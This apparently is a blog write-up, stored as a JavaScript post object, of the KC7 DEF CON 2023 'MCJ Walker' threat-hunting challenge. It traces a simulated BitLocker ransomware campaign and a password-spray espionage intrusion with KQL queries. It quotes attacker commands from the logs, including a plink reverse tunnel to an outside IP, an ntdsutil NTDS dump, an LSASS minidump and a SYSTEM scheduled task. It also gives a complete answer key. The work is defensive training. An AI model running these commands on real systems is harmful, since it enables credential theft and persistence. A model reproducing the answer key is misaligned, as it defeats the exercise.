/**
 * Post: DefCon 2023 Write-Up: MCJ Walker, An Impossible Identity Crisis
 */
window.PL1_POSTS.push({
  slug: "defcon2023-writeup-impossible-identity-crisis",
  title: "DefCon 2023 Write-Up: An Impossible Identity Crisis",
  subtitle: "Full walkthrough of the DEF CON 2023 KC7 expert module: unwinding a 164-host BitLocker ransomware wave and a stealth password-spray espionage intrusion in parallel. This challenge's difficulty is `Don't Bother` and is expected to take 10h+ hours to solve for an experienced analyst.",
  date: "2026-12-15",
  readTime: "18 min read",
  category: ["THREAT HUNTING", "WRITE-UP"],
  mitre: ["T1566.002", "T1110.003", "T1003.001", "T1003.003", "T1053.005", "T1486"],
  summary: "Complete tracing of a 336-email BitLocker ransomware campaign alongside a Volt Typhoon-style Domain Admin and R&D exfiltration intrusion.",
  sections: [
    {
      id: "scenario-and-kql-warmup",
      heading: "01. Scenario & Section 1 KQL Warmup",
      blocks: [
        {
          type: "p",
          text: "Built for **DEF CON 2023**, KC7's **MCJ Walker: An Impossible Identity Crisis** drops you into the year **2323** inside post-apocalyptic Washington, D.C., defending the **Madam C.J. Walker Manufacturing Company** (`mcjwalker.com`, `1,867` employees). Behind the `CJWalker` database (`kc7001.eastus/CJWalker`, 9 log tables), two separate adversaries are operating at the same time: a loud BitLocker ransomware crew and a stealthy espionage group hunting MCJ Walker's secret *Scooter Energy Research* program."
        },
        {
          type: "p",
          text: "Section 1 (`A QUICK KQL 101`, 9/9 questions) warms up core KQL joins and aggregations across `Employees`, `Email`, `OutboundNetworkEvents`, and `PassiveDns`: confirming `1,867` employees, identifying `Shirley Jackson` at `10.10.0.1`, counting `46` emails to `Wayne Sutton`, `6,017` distinct senders at `scavengers-r-us.org`, `61` URLs visited by `Patricia Robinson`, `60` PassiveDns domains containing `power`, `196.98.239.46` for `critical-power.net`, and `369` unique URLs browsed by employees named `Karen`."
        },
        {
          type: "code",
          language: "kql",
          title: "s1_kql_warmup_pivots.kql",
          code: `// Quick entity-to-telemetry pivots from Section 1
Employees
| where ip_addr == "10.10.0.1"
| project name, username, role, hostname

let ips = Employees | where name has "Karen" | distinct ip_addr;
OutboundNetworkEvents
| where src_ip in (ips)
| summarize unique_urls = dcount(url)`
        }
      ]
    },
    {
      id: "section-3-rage-in-apocalypse",
      heading: "02. Section 3: Rage in the Apocalypse (BitLocker Ransomware)",
      blocks: [
        {
          type: "p",
          text: "The loud incident begins on `2323-07-31T12:26:52Z` when **`XOGC-DESKTOP`** (owned by Warehouse Supervisor **`Dan Haley`**, `dahaley`, `10.10.2.24`) modifies **`HKLM\\SOFTWARE\\Policies\\Microsoft\\FVE`** (`RecoveryKeyMessage`) with a BitLocker ransom note pointing to **`killmonger@onionmail.org`**. Over the next 3.5 hours until `2323-07-31T15:56:33Z` (`SZZA-MACHINE`), **`164`** employees/hosts see the ransom message, accompanied by `net stop eventlog /y` and `Install-WindowsFeature BitLocker`."
        },
        {
          type: "p",
          text: "Rewinding five days to `2323-07-26` uncovers how the attackers staged access on `XOGC-DESKTOP`: they ran `plink.exe -N -T -R 0.0.0.0:1251:127.0.0.1:3389 102.17.151.174 -P 22 -l forward -pw Socks@123 -no-antispoof` (`102.17.151.174`, password `Socks@123`), and moved a malicious `dllhost.exe` (`e3eac25c3beb77ffed609c53b447a81ec8a0e20fb94a6442a51d72ca9e6f7cd2`, detected by Fortinet on VirusTotal as **`Riskware/Frp`**, Fast Reverse Proxy) into `C:\\ProgramData\\Microsoft\\Windows\\DllHost\\`."
        },
        {
          type: "p",
          text: "Seconds before `dllhost.exe` appeared (`2323-07-26 12:10:15Z`), Dan Haley downloaded **`Renewable_Energy_Investment.docx`** (`31beba2309b31bf6523431e5f8859ce33cb889d10e02ad93ce7cb25fa6368ec7`) from `https://renewableenergy.com/public/share/published/Renewable_Energy_Investment.docx` via an email sent at **`2323-07-26T11:47:24Z`** from **`org_competition@yandex.com`** (`reply_to`: **`org@yandex.com`**) with subject **`[EXTERNAL] FW: Critical: Energy Supply Chain Disruption Alert.`** (`17` targets in that wave). Pivoting across `org@yandex.com` (`115` users), its 9 linked domains (`134` users, `9` distinct subjects, least-used domain **`energy-power.net`**), and **`12`** co-hosted `PassiveDns` sibling domains exposes the full phishing campaign: **`336`** total emails sent, **`305`** allowed (`241` CLEAN + `64` SUSPICIOUS), and **`305`** file downloads across `301` hosts."
        },
        {
          type: "code",
          language: "kql",
          title: "s3_ransomware_and_phishing_expansion.kql",
          code: `// Scope BitLocker ransom note impact and earliest/latest timestamps
ProcessEvents
| where process_commandline has "RecoveryKeyMessage"
| summarize hosts = dcount(hostname), first = min(timestamp), last = max(timestamp)

// Expand phishing infrastructure via reply_to -> domains -> PassiveDns siblings
let doms = Email
| where sender == "org@yandex.com" or reply_to == "org@yandex.com"
| extend d = tostring(parse_url(link).Host)
| where isnotempty(d)
| distinct d;
let ips = PassiveDns | where domain == "energy-power.net" | distinct ip;
PassiveDns | where ip in (ips) | summarize dcount(domain), make_set(domain)`
        }
      ]
    },
    {
      id: "section-2-ghost-in-the-wire",
      heading: "03. Section 2: Ghost in the Wire (Stealth Espionage & Domain Admin Compromise)",
      blocks: [
        {
          type: "p",
          text: "While the noisy BitLocker wave grabs attention, Section 2 reveals a separate stealth intrusion targeting MCJ Walker's *Scooter Energy Research* project. Searching `ProcessEvents` for Base64-encoded PowerShell (`-enc`) exposes a two-stage collection and exfiltration chain executed on `2323-07-30` across **`4`** R&D Directors' machines (`IYIP-DESKTOP` / Shirley Jackson, `JP0X-DESKTOP` / Annie Easley, `JIRM-MACHINE` / Charles Drew, and `9A2B-MACHINE` / Benjamin Banneker): copying `*.docx,*.ppt,*.pdf,*.xlsx` into `C:\\ScooterEnergyResearch`, compressing into **`ScooterEnergyResearch.zip`**, and emailing it via an obfuscated `[ChaR[]]` `Send-MailMessage` command with subject **`Game Set Match`**."
        },
        {
          type: "p",
          text: "Persistence across victims relied on an hourly SYSTEM scheduled task (`schtasks /create /sc hourly /tn \"IsThisYourKing\" /tr \"C:\\\\Windows\\\\Temp\\\\ggwp.exe\" /ru SYSTEM`). Tracing how the actor reached the R&D hosts leads straight to **`DOMAIN_CONTROLLER_01`**, where **`teberry_domain_admin`** (Teresa Berry's Domain Admin account) ran **`ntdsutil \"ac i ntds \"ifm\" \"create full C:\\Windows\\Temp\\Ntds_dit\" q q`** at **`2323-07-30T15:29:43Z`** to dump Active Directory credentials."
        },
        {
          type: "p",
          text: "Working backward shows how `teberry_domain_admin` was stolen: Teresa Berry had previously RDP'd into Sales Rep **`jodrahota`**'s workstation (`XCMX-MACHINE`) on `2323-06-11`, leaving her Domain Admin token in LSASS memory. On `2323-07-26`, the attackers compromised `jodrahota` and dumped LSASS via `comsvc.dll, Minidump 552 C:\\Windows\\Temp\\host.dmp full`. Four days later (`2323-07-30 14:46:26Z`), they pivoted from another already-compromised host (`9Z3U-DESKTOP`, `10.10.3.98`, owned by **`biharrell`**) to RDP into `DOMAIN_CONTROLLER_01` as `teberry_domain_admin`. And where did initial access come from? A distributed **`Password Spray`** against `MAIL-SERVER01` using a uniform macOS Firefox 69 User-Agent, targeting **`718`** accounts and compromising **`46`** of them, including `biharrell` on **`2323-06-22T11:33:58Z`**."
        },
        {
          type: "code",
          language: "kql",
          title: "s2_espionage_domain_admin_and_spray.kql",
          code: `// Trace DC NTDS.dit dumping and the pivot workstation (biharrell -> DOMAIN_CONTROLLER_01)
ProcessEvents
| where hostname == "DOMAIN_CONTROLLER_01" and process_commandline has "ntdsutil"
| project timestamp, username, process_commandline

AuthenticationEvents
| where hostname == "DOMAIN_CONTROLLER_01" and username == "teberry_domain_admin"
| join kind=inner (Employees | project ip_addr, username, name, hostname) on $left.src_ip == $right.ip_addr

// Measure distributed Password Spray scope by its signature User-Agent
AuthenticationEvents
| where user_agent == "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.14; rv:69.0) Gecko/20100101 Firefox/69.0"
| summarize targeted = dcount(username), compromised = dcountif(username, result == "Successful Login")`
        }
      ]
    },
    {
      id: "complete-answer-reference",
      heading: "04. Complete Verified Answer Reference (58/58)",
      blocks: [
        {
          type: "table",
          headers: ["Section", "Question Focus", "Verified Answer"],
          rows: [
            [
              "S1 Q1 to Q9",
              "Warmup (`done`, company size, Shirley Jackson, Wayne Sutton, scavengers-r-us, Patricia, power domains, 196. IP, Karen URLs)",
              "`done`, `1867`, `Shirley Jackson`, `46`, `6017`, `61`, `60`, `196.98.239.46`, `369`"
            ],
            [
              "S3 Q1 to Q8",
              "Ransom contact, FVE key, host count, first/last note, host/owner/role",
              "`killmonger@onionmail.org`, `HKLM\\SOFTWARE\\Policies\\Microsoft\\FVE`, `164`, `2323-07-31T12:26:52Z`, `2323-07-31T15:56:33Z`, `XOGC-DESKTOP`, `Dan Haley`, `Warehouse Supervisor`"
            ],
            [
              "S3 Q9 to Q12",
              "BitLocker install, eventlog stop, DllHost mkdir/move",
              "`ADD-WindowsFeature BitLocker -Restart`, `net stop eventlog /y`, `mkdir ...\\DllHost\\`, `move /Y dllhost.exe ...`"
            ],
            [
              "S3 Q13 to Q18",
              "Plink IP & password, dllhost SHA256, lure docx & SHA256, Fortinet VT verdict",
              "`102.17.151.174`, `Socks@123`, `e3eac25c...7cd2`, `Renewable_Energy_Investment.docx`, `31beba23...8ec7`, `Riskware/Frp`"
            ],
            [
              "S3 Q19 to Q26",
              "Download URL, domain, email timestamp, sender, subject, wave count, exact subject count, reply_to",
              "`https://renewableenergy.com/.../Renewable_Energy_Investment.docx`, `renewableenergy.com`, `2323-07-26T11:47:24Z`, `org_competition@yandex.com`, `[EXTERNAL] FW: Critical: Energy Supply Chain Disruption Alert.`, `17`, `17`, `org@yandex.com`"
            ],
            [
              "S3 Q27 to Q34",
              "org@yandex targets, domain targets, subjects, rarest domain, PassiveDns siblings, total sent, allowed, downloaded",
              "`115`, `134`, `9`, `energy-power.net`, `12`, `336`, `305`, `305`"
            ],
            [
              "S2 Q1 to Q5",
              "Exfil archive, R&D hosts, gather cmd, compress cmd, exfil email subject",
              "`ScooterEnergyResearch.zip`, `4`, `Get-ChildItem ... Copy-Item`, `Compress-Archive ...`, `Game Set Match`"
            ],
            [
              "S2 Q6 to Q10",
              "Persistence task, NTDS dump cmd, DC admin, LSASS pivot user, compromise time",
              "`schtasks ... \"IsThisYourKing\" ... ggwp.exe`, `ntdsutil \"ac i ntds \"ifm\" ...`, `teberry_domain_admin`, `jodrahota`, `2323-07-30T15:29:43Z`"
            ],
            [
              "S2 Q11 to Q15",
              "Initial access attack, targeted accounts, compromised accounts, DC pivot owner, biharrell compromise time",
              "`Password Spray`, `718`, `46`, `biharrell`, `2323-06-22T11:33:58Z`"
            ]
          ]
        },
        {
          type: "callout",
          variant: "tip",
          label: "DEFENSIVE TAKEAWAY",
          text: "Noisy ransomware is often either a smokescreen or a separate crew taking advantage of weak hygiene. Tiered admin isolation (never RDP'ing Domain Admins onto standard sales workstations like `XCMX-MACHINE`), MFA on all externally reachable mail accounts to stop password sprays, and hunting obfuscated PowerShell (`-enc` and `ChaR[]` assembly) shut down the silent espionage chain early."
        }
      ]
    }
  ]
});
